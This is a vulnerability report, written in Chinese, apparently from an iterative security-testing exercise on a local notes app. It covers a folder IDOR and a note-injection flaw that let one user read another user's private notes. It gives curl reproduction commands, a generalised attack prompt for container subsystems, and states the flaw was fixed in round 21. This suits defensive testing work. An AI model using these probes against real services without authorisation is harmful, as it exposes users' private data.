# VULN-035 文件夹子系统越权读 + 笔记注入 → 跨用户读取私密笔记

- type: Broken-Access-Control / IDOR / Indirect-Read
- discovered_round: 20
- severity: high
- endpoint: GET /api/folders/:id ; POST /api/folders/:id/notes
- repro:
  ```bash
  # 向量1：读他人文件夹（含其中笔记全文）
  curl -s http://localhost:3000/api/folders/<victim folder> -H "Authorization: Bearer $MAL"   # 200 + victim 笔记全文
  # 向量2：把他人私密笔记加进自己文件夹再读
  curl -s -X POST http://localhost:3000/api/folders/<my folder>/notes -H 'Content-Type: application/json' -H "Authorization: Bearer $MAL" -d '{"noteId":<victim note>}'   # 200
  curl -s http://localhost:3000/api/folders/<my folder> -H "Authorization: Bearer $MAL"   # notes:[{victim 笔记全文}]
  ```
- evidence: GET /api/folders/:id 对非所有者 200 且回显文件夹内笔记全文；PUT/DELETE 对非所有者 403（写侧正确）；POST /api/folders/:id/notes 接受任意 noteId（不校验笔记归属），加入他人私密笔记后经 GET 文件夹读出。
- root_cause_guess: folder GET 漏 owner 校验；加入笔记未校验 noteId 对调用者可读。
- attack_prompt: 新增「容器/集合」子系统（folder/collection/album/playlist/board），除测容器 CRUD 归属（GET/PUT/DELETE :id 各测——常见 PUT/DELETE 有校验但 GET 漏），更要测「把子项加入容器」是否校验子项归属：把他人私有子项 id 加进你自己的容器，再读容器；若容器读取把子项内容带出，即经容器间接读取他人私有数据。这是 copy/comments 之外又一类间接读通道。判据：容器读取端点吐出你本无权访问的子项内容。
- status: fixed-in-round-21 (regression-verified by attacker: GET others' folder -> 403; adding an unreadable note to own folder -> 403)
